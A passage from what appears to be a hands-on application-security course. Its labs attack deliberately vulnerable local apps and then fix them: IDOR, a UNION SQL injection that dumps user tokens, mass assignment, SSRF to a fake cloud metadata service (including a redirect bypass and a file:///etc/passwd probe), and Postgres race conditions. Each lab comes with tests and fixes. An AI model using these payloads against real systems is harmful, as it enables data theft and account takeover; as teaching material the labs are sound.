            "Run bandit on both files and compare what it found with what the tests found.",
            "Run bash break_it.sh to remove the tenant clause on purpose and watch the suite catch it."
          ]
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "app_vuln.py. Seeded with two tenants. Bearer tokens tok-ada and tok-bob stand in for a login. Three handlers trust the client: get_invoice never checks the tenant, search_tasks builds SQL with an f-string, update_me writes every column the body names.",
          "source": "import sqlite3\n\nfrom flask import Flask, g, jsonify, request\n\nSCHEMA = \"\"\"\nCREATE TABLE users (id INTEGER PRIMARY KEY, token TEXT UNIQUE, email TEXT,\n                    display_name TEXT, role TEXT, tenant_id TEXT);\nCREATE TABLE invoices (id INTEGER PRIMARY KEY, tenant_id TEXT, total INTEGER);\nCREATE TABLE tasks (id INTEGER PRIMARY KEY, tenant_id TEXT, title TEXT);\nINSERT INTO users VALUES (1, 'tok-ada', 'ada@acme.example', 'Ada', 'member', 'acme'),\n                         (2, 'tok-bob', 'bob@globex.example', 'Bob', 'member', 'globex');\nINSERT INTO invoices VALUES (1042, 'acme', 900), (1043, 'globex', 250000);\nINSERT INTO tasks VALUES (1, 'acme', 'Ship invoices'), (2, 'globex', 'Secret merger plan');\n\"\"\"\nCOLUMNS = {\"email\", \"display_name\", \"role\", \"tenant_id\"}\n\n\ndef make_app():\n    app = Flask(__name__)\n    db = sqlite3.connect(\":memory:\", check_same_thread=False)\n    db.row_factory = sqlite3.Row\n    db.executescript(SCHEMA)\n\n    @app.before_request\n    def authenticate():\n        token = request.headers.get(\"Authorization\", \"\").removeprefix(\"Bearer \")\n        g.user = db.execute(\"SELECT * FROM users WHERE token = :token\", {\"token\": token}).fetchone()\n        if g.user is None:\n            return jsonify(error=\"unauthenticated\"), 401\n\n    @app.get(\"/invoices/<int:invoice_id>\")\n    def get_invoice(invoice_id):\n        row = db.execute(\"SELECT * FROM invoices WHERE id = :id\", {\"id\": invoice_id}).fetchone()\n        return (jsonify(dict(row)), 200) if row else (jsonify(error=\"not found\"), 404)\n\n    @app.get(\"/tasks/search\")\n    def search_tasks():\n        q = request.args.get(\"q\", \"\")\n        sql = f\"SELECT id, title FROM tasks WHERE tenant_id = '{g.user['tenant_id']}' AND title LIKE '%{q}%'\"\n        return jsonify([dict(r) for r in db.execute(sql)])\n\n    @app.get(\"/users/me\")\n    def get_me():\n        row = db.execute(\"SELECT id, email, display_name, role, tenant_id FROM users WHERE id = :id\", {\"id\": g.user[\"id\"]}).fetchone()\n        return jsonify(dict(row))\n\n    @app.patch(\"/users/me\")\n    def update_me():\n        body = {k: v for k, v in request.get_json().items() if k in COLUMNS}\n        sets = \", \".join(f\"{k} = :{k}\" for k in body)\n        db.execute(f\"UPDATE users SET {sets} WHERE id = :id\", {**body, \"id\": g.user[\"id\"]})\n        db.commit()\n        return get_me()\n\n    return app"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "attack.sh. Ada belongs to acme. She reads a globex invoice, pulls every user token through the search box, then makes herself admin of globex.",
          "source": "flask --app 'app_vuln:make_app()' run --port 5192 >/dev/null 2>&1 &\nsleep 1.5\nB=http://127.0.0.1:5192\nADA='Authorization: Bearer tok-ada'\n\necho '--- 1. IDOR: Ada (acme) asks for invoice 1043, which belongs to globex'\ncurl -s -H \"$ADA\" $B/invoices/1043\n\necho '--- 2. SQL injection: UNION pulls every user token through the search box'\ncurl -s -G -H \"$ADA\" $B/tasks/search --data-urlencode \"q=zzz%' UNION SELECT id, email || ' ' || token FROM users --\"\n\necho '--- 3. Mass assignment: Ada makes herself admin of tenant globex'\ncurl -s -X PATCH -H \"$ADA\" -H 'Content-Type: application/json' \\\n  -d '{\"role\":\"admin\",\"tenant_id\":\"globex\"}' $B/users/me\necho '--- 3b. her own token now lists the globex tenant tasks'\ncurl -s -G -H \"$ADA\" $B/tasks/search --data-urlencode 'q='\nkill %1"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Step 1 returned another tenant's invoice, step 2 returned both users' emails and tokens through a search box, and step 3 changed Ada's role and tenant, after which a plain search listed the globex tenant's task.",
          "source": "--- 1. IDOR: Ada (acme) asks for invoice 1043, which belongs to globex\n{\"id\":1043,\"tenant_id\":\"globex\",\"total\":250000}\n--- 2. SQL injection: UNION pulls every user token through the search box\n[{\"id\":1,\"title\":\"ada@acme.example tok-ada\"},{\"id\":2,\"title\":\"bob@globex.example tok-bob\"}]\n--- 3. Mass assignment: Ada makes herself admin of tenant globex\n{\"display_name\":\"Ada\",\"email\":\"ada@acme.example\",\"id\":1,\"role\":\"admin\",\"tenant_id\":\"globex\"}\n--- 3b. her own token now lists the globex tenant tasks\n[{\"id\":2,\"title\":\"Secret merger plan\"}]"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "app_fixed.py. The invoice query is scoped by the session tenant, the search pattern is bound, and PATCH accepts only display_name and answers 422 for anything else.",
          "source": "import sqlite3\n\nfrom flask import Flask, g, jsonify, request\n\nfrom app_vuln import SCHEMA\n\nEDITABLE = {\"display_name\"}\n\n\ndef make_app():\n    app = Flask(__name__)\n    db = sqlite3.connect(\":memory:\", check_same_thread=False)\n    db.row_factory = sqlite3.Row\n    db.executescript(SCHEMA)\n\n    @app.before_request\n    def authenticate():\n        token = request.headers.get(\"Authorization\", \"\").removeprefix(\"Bearer \")\n        g.user = db.execute(\"SELECT * FROM users WHERE token = :token\", {\"token\": token}).fetchone()\n        if g.user is None:\n            return jsonify(error=\"unauthenticated\"), 401\n\n    @app.get(\"/invoices/<int:invoice_id>\")\n    def get_invoice(invoice_id):\n        row = db.execute(\n            \"SELECT * FROM invoices WHERE id = :id AND tenant_id = :tenant\",\n            {\"id\": invoice_id, \"tenant\": g.user[\"tenant_id\"]},\n        ).fetchone()\n        return (jsonify(dict(row)), 200) if row else (jsonify(error=\"not found\"), 404)\n\n    @app.get(\"/tasks/search\")\n    def search_tasks():\n        q = request.args.get(\"q\", \"\")\n        rows = db.execute(\n            \"SELECT id, title FROM tasks WHERE tenant_id = :tenant AND title LIKE :pattern\",\n            {\"tenant\": g.user[\"tenant_id\"], \"pattern\": f\"%{q}%\"},\n        )\n        return jsonify([dict(r) for r in rows])\n\n    @app.get(\"/users/me\")\n    def get_me():\n        row = db.execute(\"SELECT id, email, display_name, role, tenant_id FROM users WHERE id = :id\", {\"id\": g.user[\"id\"]}).fetchone()\n        return jsonify(dict(row))\n\n    @app.patch(\"/users/me\")\n    def update_me():\n        body = request.get_json()\n        unknown = sorted(set(body) - EDITABLE)\n        if unknown:\n            return jsonify(error=\"fields not editable\", fields=unknown), 422\n        for field, value in body.items():\n            db.execute(f\"UPDATE users SET {field} = :value WHERE id = :id\", {\"value\": value, \"id\": g.user[\"id\"]})\n        db.commit()\n        return get_me()\n\n    return app"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "test_security.py. Six tests, each phrased as the behaviour you want. Three of them are positive controls (own invoice, own search, display name) so a fix that just blocks everything would also fail.",
          "source": "import importlib\nimport os\n\nimport pytest\n\nmodule = importlib.import_module(os.environ.get(\"APP_MODULE\", \"app_fixed\"))\nADA = {\"Authorization\": \"Bearer tok-ada\"}\n\n\n@pytest.fixture\ndef client():\n    return module.make_app().test_client()\n\n\ndef test_tenant_cannot_read_another_tenants_invoice(client):\n    assert client.get(\"/invoices/1043\", headers=ADA).status_code == 404\n\n\ndef test_tenant_can_still_read_its_own_invoice(client):\n    assert client.get(\"/invoices/1042\", headers=ADA).get_json()[\"total\"] == 900\n\n\ndef test_search_payload_cannot_widen_the_tenant_filter(client):\n    resp = client.get(\"/tasks/search\", query_string={\"q\": \"x%' OR 1=1 --\"}, headers=ADA)\n    assert resp.get_json() == []\n\n\ndef test_search_still_finds_own_tasks(client):\n    resp = client.get(\"/tasks/search\", query_string={\"q\": \"invoices\"}, headers=ADA)\n    assert [t[\"title\"] for t in resp.get_json()] == [\"Ship invoices\"]\n\n\ndef test_member_cannot_promote_self_or_switch_tenant(client):\n    resp = client.patch(\"/users/me\", json={\"role\": \"admin\", \"tenant_id\": \"globex\"}, headers=ADA)\n    assert resp.status_code == 422\n    me = client.get(\"/users/me\", headers=ADA).get_json()\n    assert (me[\"role\"], me[\"tenant_id\"]) == (\"member\", \"acme\")\n\n\ndef test_display_name_is_editable(client):\n    resp = client.patch(\"/users/me\", json={\"display_name\": \"Ada L.\"}, headers=ADA)\n    assert resp.get_json()[\"display_name\"] == \"Ada L.\""
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output against the vulnerable module (APP_MODULE=app_vuln). The three attack tests fail and the three positive controls pass.",
          "source": "F.F.F.                                                                   [100%]\n=========================== short test summary info ============================\nFAILED test_security.py::test_tenant_cannot_read_another_tenants_invoice - As...\nFAILED test_security.py::test_search_payload_cannot_widen_the_tenant_filter\nFAILED test_security.py::test_member_cannot_promote_self_or_switch_tenant - a...\n3 failed, 3 passed in 0.30s"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real bandit output (1.9.4). It flagged the f-string search on line 39 of app_vuln.py (a true positive), two lines that build SQL from a fixed set of column names (false positives), and nothing about the missing tenant check or the mass assignment.",
          "source": "app_fixed.py:52  B608 MEDIUM/MEDIUM  Possible SQL injection vector through string-based query construction.\napp_vuln.py:39  B608 MEDIUM/LOW  Possible SQL injection vector through string-based query construction.\napp_vuln.py:51  B608 MEDIUM/MEDIUM  Possible SQL injection vector through string-based query construction."
        },
        {
          "type": "p",
          "text": "**Break it on purpose.** Someone refactors the query and drops the tenant clause. The script makes that edit to a copy of the fixed app and runs the same tests. Read from symptom to cause: the assertion says 200 where 404 was expected, the request is invoice 1043 as Ada, and the diff shows the clause missing."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "break_it.sh. Produces app_broken.py by deleting the tenant clause from the fixed query, shows the diff, then runs the same tests against it.",
          "source": "sed -e 's/ AND tenant_id = :tenant\",$/\",/' \\\n    -e 's/{\"id\": invoice_id, \"tenant\": g.user\\[\"tenant_id\"\\]},/{\"id\": invoice_id},/' app_fixed.py > app_broken.py\ndiff app_fixed.py app_broken.py\nAPP_MODULE=app_broken pytest -q --tb=line -rf"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Only the invoice test fails, and it points at the exact request. The other five pass, which is a reminder that each test guards one rule.",
          "source": "26,27c26,27\n<             \"SELECT * FROM invoices WHERE id = :id AND tenant_id = :tenant\",\n<             {\"id\": invoice_id, \"tenant\": g.user[\"tenant_id\"]},\n---\n>             \"SELECT * FROM invoices WHERE id = :id\",\n>             {\"id\": invoice_id},\nF.....                                                                   [100%]\n=================================== FAILURES ===================================\nE   AssertionError: assert 200 == 404\n     +  where 200 = <WrapperTestResponse streamed [200 OK]>.status_code\n     +    where <WrapperTestResponse streamed [200 OK]> = get('/invoices/1043', headers={'Authorization': 'Bearer tok-ada'})\n     +      where get = <FlaskClient <Flask 'app_broken'>>.get\ntest_security.py:16: AssertionError: assert 200 == 404\n=========================== short test summary info ============================\nFAILED test_security.py::test_tenant_cannot_read_another_tenants_invoice - As...\n1 failed, 5 passed in 0.35s"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Cleanup. The app uses an in-memory database and the script stops its own server, so removing the directory is enough.",
          "source": "cd .. && rm -r lab1"
        }
      ]
    },
    {
      "id": "lab-2-ssrf-against-a-fake-metadata-service",
      "title": "Lab 2: SSRF against a fake metadata service, then contain it",
      "blocks": [
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: time and prerequisites",
          "text": "About 35 minutes. Python 3.12, Flask, requests, curl and jq. Everything runs on 127.0.0.1 with a fake metadata service returning obviously fake credentials; the two example.com requests need internet access and can be skipped. No cloud account is touched."
        },
        {
          "type": "p",
          "text": "Goal: stand up a fake metadata endpoint on loopback, attack a URL-preview feature to read its fake credentials, see what changes when the service requires an IMDSv2-style token, then replace the fetcher with one that resolves, validates, connects to the validated address and revalidates every redirect."
        },
        {
          "type": "list",
          "ordered": true,
          "items": [
            "Create a directory lab2 and save the seven listings below.",
            "Read fake_imds.py: v1 answers any GET; v2 needs a token minted by a PUT, and refuses a PUT carrying X-Forwarded-For, as the EC2 documentation describes.",
            "Run bash run_lab2.sh and read four parts. A: the vulnerable fetcher against the v1 service. B: the same SSRF against v2.",
            "C: the fixed fetcher refuses a direct metadata URL, a decimal-encoded loopback address, a redirect to the metadata URL and a file URL, and still fetches public pages over http and https.",
            "D, the break-it step: a fetcher that validates only the first URL leaks through a redirect."
          ]
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "fake_imds.py. A stand-in for the instance metadata service on 127.0.0.1:5200. IMDS_MODE=v1 answers every GET; v2 requires the token header.",
          "source": "import json\nimport os\nimport secrets\nfrom http.server import BaseHTTPRequestHandler, HTTPServer\n\nMODE = os.environ.get(\"IMDS_MODE\", \"v1\")\nTOKENS = set()\nCREDS = {\"Code\": \"Success\", \"AccessKeyId\": \"ASIAFAKEFAKEFAKE0000\",\n         \"SecretAccessKey\": \"fake-secret-not-real\", \"Token\": \"fake-session-token\"}\nROLE_PATH = \"/latest/meta-data/iam/security-credentials/task-api-role\"\n\n\nclass Handler(BaseHTTPRequestHandler):\n    def _send(self, status, body):\n        data = body.encode()\n        self.send_response(status)\n        self.send_header(\"Content-Length\", str(len(data)))\n        self.end_headers()\n        self.wfile.write(data)\n\n    def do_PUT(self):\n        if self.path != \"/latest/api/token\" or \"X-Forwarded-For\" in self.headers:\n            return self._send(403, \"forbidden\")\n        token = secrets.token_urlsafe(24)\n        TOKENS.add(token)\n        self._send(200, token)\n\n    def do_GET(self):\n        if MODE == \"v2\" and self.headers.get(\"X-aws-ec2-metadata-token\") not in TOKENS:\n            return self._send(401, \"401 - Unauthorized\")\n        if self.path == ROLE_PATH:\n            return self._send(200, json.dumps(CREDS))\n        self._send(200, \"iam/\\nhostname\\ninstance-id\")\n\n    def log_message(self, *args):\n        pass\n\n\nHTTPServer((\"127.0.0.1\", 5200), Handler).serve_forever()"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "evil_redirector.py. Plays the attacker's public server: any GET gets a 302 pointing at the fake metadata credentials.",
          "source": "from http.server import BaseHTTPRequestHandler, HTTPServer\n\nTARGET = \"http://127.0.0.1:5200/latest/meta-data/iam/security-credentials/task-api-role\"\n\n\nclass Handler(BaseHTTPRequestHandler):\n    def do_GET(self):\n        self.send_response(302)\n        self.send_header(\"Location\", TARGET)\n        self.end_headers()\n\n    def log_message(self, *args):\n        pass\n\n\nHTTPServer((\"127.0.0.1\", 5202), Handler).serve_forever()"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "preview_vuln.py. The feature as first written: fetch whatever URL the user gives and return the first 300 characters.",
          "source": "import requests\nfrom flask import Flask, jsonify, request\n\napp = Flask(__name__)\n\n\n@app.get(\"/preview\")\ndef preview():\n    url = request.args[\"url\"]\n    upstream = requests.get(url, timeout=3)\n    return jsonify(status=upstream.status_code, body=upstream.text[:300])"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "safe_fetch.py. Resolve, classify every returned address, connect to the validated IP with the original hostname kept for the Host header and TLS server name, follow redirects by hand with a hop limit, cap the body size. extra_allowed is a test seam and is empty in production.",
          "source": "import http.client\nimport ipaddress\nimport socket\nimport ssl\nfrom urllib.parse import urljoin, urlparse, urlunsplit\n\nMAX_HOPS = 3\nMAX_BYTES = 64 * 1024\n\n\nclass Blocked(Exception):\n    pass\n\n\ndef resolve_public(host, port, extra_allowed=frozenset()):\n    infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)\n    addresses = sorted({info[4][0] for info in infos})\n    for address in addresses:\n        ip = ipaddress.ip_address(address)\n        if ip.version == 6 and ip.ipv4_mapped:\n            ip = ip.ipv4_mapped\n        if not ip.is_global and (address, port) not in extra_allowed:\n            raise Blocked(f\"{host} resolves to non-public address {address}\")\n    return addresses[0]\n\n\nclass PinnedHTTPSConnection(http.client.HTTPSConnection):\n    def __init__(self, host, ip, port, timeout):\n        super().__init__(host, port, timeout=timeout, context=ssl.create_default_context())\n        self._pinned_ip = ip\n\n    def connect(self):\n        raw = socket.create_connection((self._pinned_ip, self.port), self.timeout)\n        self.sock = self._context.wrap_socket(raw, server_hostname=self.host)\n\n\ndef fetch(url, extra_allowed=frozenset()):\n    for _ in range(MAX_HOPS + 1):\n        parts = urlparse(url)\n        if parts.scheme not in (\"http\", \"https\") or not parts.hostname:\n            raise Blocked(\"only http and https URLs with a host\")\n        port = parts.port or (443 if parts.scheme == \"https\" else 80)\n        ip = resolve_public(parts.hostname, port, extra_allowed)\n        if parts.scheme == \"https\":\n            conn = PinnedHTTPSConnection(parts.hostname, ip, port, timeout=3)\n        else:\n            conn = http.client.HTTPConnection(ip, port, timeout=3)\n        target = urlunsplit((\"\", \"\", parts.path or \"/\", parts.query, \"\"))\n        conn.request(\"GET\", target, headers={\"Host\": parts.netloc})\n        resp = conn.getresponse()\n        if resp.status in (301, 302, 303, 307, 308):\n            url = urljoin(url, resp.getheader(\"Location\", \"\"))\n            continue\n        return resp.status, resp.read(MAX_BYTES).decode(errors=\"replace\")\n    raise Blocked(\"too many redirects\")"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "preview_fixed.py. Errors return one generic message so the endpoint cannot be used to probe the internal network by error text.",
          "source": "import os\n\nfrom flask import Flask, jsonify, request\n\nfrom safe_fetch import Blocked, fetch\n\napp = Flask(__name__)\nLAB_ALLOWED = {(\"127.0.0.1\", 5202)} if os.environ.get(\"LAB_ALLOW_REDIRECTOR\") else frozenset()\n\n\n@app.get(\"/preview\")\ndef preview():\n    try:\n        status, body = fetch(request.args[\"url\"], extra_allowed=LAB_ALLOWED)\n    except (Blocked, OSError):\n        return jsonify(error=\"destination not allowed or unreachable\"), 400\n    return jsonify(status=status, body=body[:300])"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "preview_naive.py. The broken variant used in the break-it step: it validates the first URL, then hands it to requests, which follows redirects without checking them.",
          "source": "import os\nfrom urllib.parse import urlparse\n\nimport requests\nfrom flask import Flask, jsonify, request\n\nfrom safe_fetch import Blocked, resolve_public\n\napp = Flask(__name__)\nLAB_ALLOWED = {(\"127.0.0.1\", 5202)} if os.environ.get(\"LAB_ALLOW_REDIRECTOR\") else frozenset()\n\n\n@app.get(\"/preview\")\ndef preview():\n    url = request.args[\"url\"]\n    parts = urlparse(url)\n    try:\n        resolve_public(parts.hostname, parts.port or 80, LAB_ALLOWED)\n    except (Blocked, OSError):\n        return jsonify(error=\"destination not allowed or unreachable\"), 400\n    upstream = requests.get(url, timeout=3)\n    return jsonify(status=upstream.status_code, body=upstream.text[:300])"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "run_lab2.sh. Runs all four parts. The LAB_ALLOW_REDIRECTOR variable allows one loopback port (the attacker's redirector) so the first hop is permitted and the test reaches the second hop, where the real check happens.",
          "source": "IMDS=http://127.0.0.1:5200/latest/meta-data/iam/security-credentials/task-api-role\nget() { curl -s -G \"$1/preview\" --data-urlencode \"url=$2\"; }\n\necho '=== A. vulnerable fetcher, IMDSv1-style metadata service'\nIMDS_MODE=v1 python fake_imds.py & IMDS_PID=$!\nflask --app preview_vuln run --port 5201 >/dev/null 2>&1 &\nsleep 1.5\nget http://127.0.0.1:5201 \"$IMDS\"\n\necho '=== B. same SSRF, metadata service requires IMDSv2 tokens'\nkill $IMDS_PID; wait $IMDS_PID 2>/dev/null\nIMDS_MODE=v2 python fake_imds.py & IMDS_PID=$!\nsleep 1\nget http://127.0.0.1:5201 \"$IMDS\"\necho '--- attacker with code execution can do PUT then GET'\nTOKEN=$(curl -s -X PUT http://127.0.0.1:5200/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')\ncurl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" \"$IMDS\"; echo\necho '--- PUT carrying X-Forwarded-For (typical of a proxy) is refused'\ncurl -s -o /dev/null -w '%{http_code}\\n' -X PUT -H 'X-Forwarded-For: 203.0.113.9' http://127.0.0.1:5200/latest/api/token\nkill $IMDS_PID; wait $IMDS_PID 2>/dev/null; IMDS_MODE=v1 python fake_imds.py & IMDS_PID=$!\npython evil_redirector.py & EVIL_PID=$!\n\necho '=== C. fixed fetcher (resolve, validate, connect to the validated IP, revalidate every hop)'\nLAB_ALLOW_REDIRECTOR=1 flask --app preview_fixed run --port 5204 >/dev/null 2>&1 &\nsleep 1.5\nF=http://127.0.0.1:5204\necho '--- direct metadata URL';        get $F \"$IMDS\"\necho; echo '--- decimal-encoded loopback';   get $F 'http://2130706433:5200/latest/meta-data/'\necho; echo '--- redirect to metadata';       get $F 'http://127.0.0.1:5202/go'\necho; echo '--- file scheme';                get $F 'file:///etc/passwd'\necho; echo '--- a real public page, http and https'\nget $F 'http://example.com/' | jq -c '{status, body_chars: (.body | length)}'\nget $F 'https://example.com/' | jq -c '{status, body_chars: (.body | length)}'\n\necho '=== D. break it on purpose: validate only the first URL, then let requests follow redirects'\nLAB_ALLOW_REDIRECTOR=1 flask --app preview_naive run --port 5205 >/dev/null 2>&1 &\nsleep 1.5\nget http://127.0.0.1:5205 \"$IMDS\"; echo\nget http://127.0.0.1:5205 'http://127.0.0.1:5202/go'; echo\nkill $(jobs -p) 2>/dev/null"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Part A leaked the fake credentials. Part B: the plain GET got 401, a PUT-then-GET returned the credentials, and a PUT with X-Forwarded-For got 403. Part C: four attack URLs were refused with one generic message and both public pages returned 200 (300 characters is the app's truncation). Part D: the first-URL-only check refused the direct URL but leaked through the redirector.",
          "source": "=== A. vulnerable fetcher, IMDSv1-style metadata service\n{\"body\":\"{\\\"Code\\\": \\\"Success\\\", \\\"AccessKeyId\\\": \\\"ASIAFAKEFAKEFAKE0000\\\", \\\"SecretAccessKey\\\": \\\"fake-secret-not-real\\\", \\\"Token\\\": \\\"fake-session-token\\\"}\",\"status\":200}\n=== B. same SSRF, metadata service requires IMDSv2 tokens\n{\"body\":\"401 - Unauthorized\",\"status\":401}\n--- attacker with code execution can do PUT then GET\n{\"Code\": \"Success\", \"AccessKeyId\": \"ASIAFAKEFAKEFAKE0000\", \"SecretAccessKey\": \"fake-secret-not-real\", \"Token\": \"fake-session-token\"}\n--- PUT carrying X-Forwarded-For (typical of a proxy) is refused\n403\n=== C. fixed fetcher (resolve, validate, connect to the validated IP, revalidate every hop)\n--- direct metadata URL\n{\"error\":\"destination not allowed or unreachable\"}\n\n--- decimal-encoded loopback\n{\"error\":\"destination not allowed or unreachable\"}\n\n--- redirect to metadata\n{\"error\":\"destination not allowed or unreachable\"}\n\n--- file scheme\n{\"error\":\"destination not allowed or unreachable\"}\n\n--- a real public page, http and https\n{\"status\":200,\"body_chars\":300}\n{\"status\":200,\"body_chars\":300}\n=== D. break it on purpose: validate only the first URL, then let requests follow redirects\n{\"error\":\"destination not allowed or unreachable\"}\n\n{\"body\":\"{\\\"Code\\\": \\\"Success\\\", \\\"AccessKeyId\\\": \\\"ASIAFAKEFAKEFAKE0000\\\", \\\"SecretAccessKey\\\": \\\"fake-secret-not-real\\\", \\\"Token\\\": \\\"fake-session-token\\\"}\",\"status\":200}"
        },
        {
          "type": "p",
          "text": "**Break it on purpose** is part D. The naive fetcher passes the test you would write first, a direct metadata URL, so it looks fixed. The second request goes to an allowed host that answers 302; the HTTP library follows it without asking and the credentials come back with 200. Symptom: credentials in the response to a harmless-looking URL. Cause: validation happened once, and the client made later connections you never inspected. Fix: take redirects out of the client's hands, as `safe_fetch.py` does, and validate each hop. Pinning the connection to the validated address is what stops DNS rebinding; this lab describes that layer and does not simulate it."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Cleanup. run_lab2.sh stops its own servers. If a run was interrupted, find and stop anything still listening on ports 5200 to 5205, then delete the directory.",
          "source": "lsof -nP -iTCP:5200-5205 -sTCP:LISTEN\nkill <pid>   # for each listed process\ncd .. && rm -r lab2"
        }
      ]
    },
    {
      "id": "lab-3-win-a-race-then-close-it",
      "title": "Lab 3: Win a race in Postgres, then close it",
      "blocks": [
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: time and prerequisites",
          "text": "About 25 minutes. Docker (postgres:16-alpine), Python 3.12 and psycopg. Everything runs against a throwaway container on port 55432 with a lab-only password. Vulnerable-case numbers are timing-dependent; atomic cases are exact."
        },
        {
          "type": "p",
          "text": "Goal: reproduce three limit-overrun bugs with twenty parallel connections, read the damage in the balance, close each with one database statement, and show that an in-process lock does not help with two application instances."
        },
        {
          "type": "list",
          "ordered": true,
          "items": [
            "Create a directory lab3 and save the three listings below.",
            "Run bash run_lab3.sh: it starts Postgres in a container named appsec-pg and runs six scenarios.",
            "Read the lines in pairs (coupon, withdrawals, webhook credits; vulnerable then atomic) and compare successes and the final balance.",
            "Run python race_lab.py again. Vulnerable counts can vary a little; atomic ones do not.",
            "Run python lock_demo.py to try the tempting fix, a lock inside the application, with two instances; then remove the container."
          ]
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "race_lab.py. Each scenario resets the tables and fires twenty threads with one connection each, released together by a barrier. The 10 ms sleep in the vulnerable functions stands in for pricing logic or a remote call between the check and the write.",
          "source": "import threading\nimport time\n\nimport psycopg\n\nDSN = \"postgresql://postgres:lab@127.0.0.1:55432/postgres\"\nBURST = 20\n\nSETUP = \"\"\"\nDROP TABLE IF EXISTS coupons, accounts, processed_events;\nCREATE TABLE coupons (code text PRIMARY KEY, redeemed_at timestamptz);\nCREATE TABLE accounts (id int PRIMARY KEY, balance int NOT NULL CHECK (balance >= 0));\nCREATE TABLE processed_events (event_id text PRIMARY KEY);\nINSERT INTO coupons VALUES ('SAVE10', NULL);\nINSERT INTO accounts VALUES (1, 100);\n\"\"\"\n\n\ndef burst(work):\n    barrier = threading.Barrier(BURST)\n    results = []\n\n    def runner():\n        with psycopg.connect(DSN) as conn:\n            barrier.wait()\n            results.append(work(conn))\n\n    threads = [threading.Thread(target=runner) for _ in range(BURST)]\n    for t in threads:\n        t.start()\n    for t in threads:\n        t.join()\n    return results\n\n\ndef redeem_check_then_act(conn):\n    row = conn.execute(\"SELECT redeemed_at FROM coupons WHERE code = 'SAVE10'\").fetchone()\n    if row[0] is not None:\n        return False\n    time.sleep(0.01)\n    conn.execute(\"UPDATE coupons SET redeemed_at = now() WHERE code = 'SAVE10'\")\n    conn.commit()\n    return True\n\n\ndef redeem_atomic(conn):\n    cur = conn.execute(\"UPDATE coupons SET redeemed_at = now() WHERE code = 'SAVE10' AND redeemed_at IS NULL\")\n    conn.commit()\n    return cur.rowcount == 1\n\n\ndef withdraw_read_modify_write(conn):\n    balance = conn.execute(\"SELECT balance FROM accounts WHERE id = 1\").fetchone()[0]\n    if balance < 10:\n        return False\n    time.sleep(0.01)\n    conn.execute(\"UPDATE accounts SET balance = %s WHERE id = 1\", (balance - 10,))\n    conn.commit()\n    return True\n\n\ndef withdraw_atomic(conn):\n    cur = conn.execute(\"UPDATE accounts SET balance = balance - 10 WHERE id = 1 AND balance >= 10\")\n    conn.commit()\n    return cur.rowcount == 1\n\n\ndef credit_check_then_insert(conn):\n    seen = conn.execute(\"SELECT 1 FROM processed_events WHERE event_id = 'evt_1'\").fetchone()\n    if seen:\n        return False\n    time.sleep(0.01)\n    conn.execute(\"UPDATE accounts SET balance = balance + 50 WHERE id = 1\")\n    conn.execute(\"INSERT INTO processed_events VALUES ('evt_1') ON CONFLICT DO NOTHING\")\n    conn.commit()\n    return True\n\n\ndef credit_insert_first(conn):\n    inserted = conn.execute(\"INSERT INTO processed_events VALUES ('evt_1') ON CONFLICT DO NOTHING\").rowcount == 1\n    if inserted:\n        conn.execute(\"UPDATE accounts SET balance = balance + 50 WHERE id = 1\")\n    conn.commit()\n    return inserted\n\n\ndef balance():\n    with psycopg.connect(DSN) as conn:\n        return conn.execute(\"SELECT balance FROM accounts WHERE id = 1\").fetchone()[0]\n\n\ndef scenario(label, work, reset=SETUP):\n    with psycopg.connect(DSN, autocommit=True) as conn:\n        conn.execute(reset)\n    wins = sum(burst(work))\n    print(f\"{label:34} {wins:>2} of {BURST} succeeded, balance now {balance()}\")\n\n\nif __name__ == \"__main__\":\n    scenario(\"coupon, check-then-act\", redeem_check_then_act)\n    scenario(\"coupon, conditional UPDATE\", redeem_atomic)\n    scenario(\"withdraw 10 x20 from 100, read-write\", withdraw_read_modify_write)\n    scenario(\"withdraw 10 x20 from 100, atomic\", withdraw_atomic)\n    scenario(\"webhook x20, check then credit\", credit_check_then_insert)\n    scenario(\"webhook x20, insert-first dedupe\", credit_insert_first)"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "run_lab3.sh",
          "source": "docker run -d --rm --name appsec-pg -e POSTGRES_PASSWORD=lab -p 55432:5432 postgres:16-alpine >/dev/null\nuntil docker exec appsec-pg pg_isready -U postgres >/dev/null 2>&1; do sleep 0.5; done\nsleep 1\npython race_lab.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output from one run. Machine speed can change the vulnerable lines slightly, but the conditional-update and insert-first lines are exact.",
          "source": "coupon, check-then-act             20 of 20 succeeded, balance now 100\ncoupon, conditional UPDATE          1 of 20 succeeded, balance now 100\nwithdraw 10 x20 from 100, read-write 20 of 20 succeeded, balance now 90\nwithdraw 10 x20 from 100, atomic   10 of 20 succeeded, balance now 0\nwebhook x20, check then credit     20 of 20 succeeded, balance now 1100\nwebhook x20, insert-first dedupe    1 of 20 succeeded, balance now 150"
        },
        {
          "type": "p",
